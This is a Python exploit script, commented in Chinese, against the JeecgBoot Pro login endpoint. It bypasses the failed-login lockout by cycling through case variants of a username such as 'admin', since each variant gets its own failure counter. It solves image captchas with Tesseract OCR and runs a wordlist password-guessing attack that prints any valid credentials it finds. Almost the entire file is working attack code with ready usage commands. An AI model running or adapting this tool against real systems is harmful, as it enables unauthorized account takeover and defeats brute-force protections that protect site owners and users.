#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JeecgBoot Pro /jeecgboot/sys/login —— 登录失败锁定「大小写变体」绕过 + OCR 验证码在线口令尝试

根因：
  * 失败计数 key = 提交的原始 username 字符串（大小写敏感）→ admin / Admin / ADMIN / aDmin 各自一个桶
  * 账号查询与口令校验大小写不敏感 → 所有变体都指向同一个真实账号
  * 锁定检查在验证码检查之前（被锁时即使不带 captcha 也直接回锁定文案）
  → 每换一个变体就换一个新桶，"5 次失败/10 分钟" 形同虚设，32 种组合 ≈ 160 次口令尝试

响应三态（message 子串）：
  该用户登录失败次数过多，请于10分钟后再次登录！  -> 该原始串的桶已锁
  验证码无效                                      -> 该串未锁，卡在验证码（桶可用 / 绕过成立）
  用户名或密码错误                                 -> 验证码通过、命中真实账号、口令错
  该用户不存在，请注册                             -> 用户查询对照（大小写不敏感，但名字不存在）

用法：
  pip install requests pillow pytesseract ; apt install tesseract-ocr
  python3 jeecg-sys-login-casebypass.py --host https://<JEECG_HOST> --user admin --check
  python3 jeecg-sys-login-casebypass.py --host https://<JEECG_HOST> --user admin --wordlist words.txt
"""

import argparse
import base64
import io
import itertools
import json
import random
import re
import sys
import time

import requests
from PIL import Image

requests.packages.urllib3.disable_warnings()

S = requests.Session()
S.trust_env = False          # 关键：不走系统代理，否则代理页会造出假 200
S.verify = False
S.headers.update({"Content-Type": "application/json",
                  "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})

BASE = ""


def post_login(username, password, captcha=None, check_key=None):
    body = {"username": username, "password": password}
    if captcha:
        body["captcha"] = captcha
        body["checkKey"] = check_key
    try:
        r = S.post(BASE + "/sys/login", data=json.dumps(body), timeout=15)
    except Exception as e:
        return {"message": "EXC:%s" % e}
    try:
        return r.json()
    except Exception:
        return {"message": "NONJSON:%s" % r.text[:120]}


def classify(j):
    m = (j or {}).get("message") or ""
    if "失败次数过多" in m:
        return "LOCKED"
    if "验证码无效" in m:
        return "CAPTCHA_GATE"
    if "不存在" in m:
        return "NO_USER"
    if "用户名或密码错误" in m:
        return "PW_WRONG"
    if (j or {}).get("success") is True or (j or {}).get("result"):
        return "OK"
    return "OTHER:" + m[:60]


def case_variants(u, limit=32):
    """按字母位枚举大小写组合，返回去重后的变体列表（每变体=一个独立失败计数桶）。"""
    idx = [i for i, c in enumerate(u) if c.isalpha()][:5]   # 最多 32 个组合
    out = []
    for mask in range(1 << len(idx)):
        s = list(u)
        for b, i in enumerate(idx):
            s[i] = s[i].upper() if (mask >> b) & 1 else s[i].lower()
        v = "".join(s)
        if v not in out:
            out.append(v)
    return out[:limit]


def new_captcha():
    key = "%d%d" % (int(time.time() * 1000), random.randint(100, 999))
    r = S.get(BASE + "/sys/randomImage/" + key, timeout=15).json()
    data = r.get("result") or ""
    b64 = data.split(",", 1)[1] if "," in data else data
    return key, Image.open(io.BytesIO(base64.b64decode(b64)))


def ocr(img):
    import pytesseract
    txt = pytesseract.image_to_string(
        img.convert("L"),
        config="--psm 7 -c tessedit_char_whitelist="
               "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789")
    return re.sub(r"[^0-9A-Za-z]", "", txt)[:5]


def check_buckets(user):
    """不发口令的桶状态探测：无 captcha 请求，被锁=锁定文案，未锁=验证码无效。"""
    probes = [user] + [v for v in case_variants(user) if v != user]
    free = []
    for v in probes:
        st = classify(post_login(v, "zz_bucket_probe"))
        print("[bucket] %-10s %s" % (v, st))
        if st == "CAPTCHA_GATE":
            free.append(v)
        time.sleep(0.5)
    print("\n可用（未锁）变体: %s" % (", ".join(free) if free else "无 —— 各变量桶已被打满，等 10 分钟 TTL 或换组合"))
    return free


def solve_and_login(user, password):
    """拉图 + OCR（识别失败就换图，换图不消耗失败计数）→ 提交一次口令。"""
    for _ in range(8):
        key, img = new_captcha()
        code = ocr(img)
        if len(code) >= 3:
            st = classify(post_login(user, password, code, key))
            return st, code
    return "OCR_FAIL", ""


def run(user, words):
    variants = case_variants(user)
    vstate = {v: "UNKNOWN" for v in variants}
    print("[*] %d 个大小写变体，%d 条口令" % (len(variants), len(words)))
    for pwd in words:
        for v in variants:
            if vstate[v] == "LOCKED":
                continue
            st, code = solve_and_login(v, pwd)
            vstate[v] = st if st != "PW_WRONG" else "CAPTCHA_GATE"
            print("[try] %-10s %-16s captcha=%-5s -> %s" % (v, pwd, code, st))
            if st == "OK":
                print("[+] 命中: username=%s password=%s" % (v, pwd))
                return v, pwd
            if st == "LOCKED":
                print("    (该变体桶已满，轮换到下一个变体)")
            time.sleep(1)
    print("[-] 字典跑完未命中；变体桶状态: %s" % json.dumps(vstate))
    return None


def main():
    global BASE
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="如 https://<JEECG_HOST>（不要带 /jeecgboot）")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--wordlist", help="每行一个口令")
    ap.add_argument("--check", action="store_true", help="只探测各变体桶状态")
    a = ap.parse_args()
    BASE = a.host.rstrip("/") + "/jeecgboot"

    # 构建确认：openapi 匿名可读 = 典型 JeecgBoot Pro
    try:
        r = S.get(BASE + "/v3/api-docs", timeout=15)
        print("[*] api-docs: HTTP %s %dB" % (r.status_code, len(r.content)))
    except Exception as e:
        print("[!] api-docs 不可达: %s" % e)

    if a.check:
        check_buckets(a.user)
        return
    if not a.wordlist:
        sys.exit("需要 --check 或 --wordlist")
    words = [l.strip() for l in open(a.wordlist, encoding="utf-8", errors="ignore") if l.strip()]
    run(a.user, words)


if __name__ == "__main__":
    main()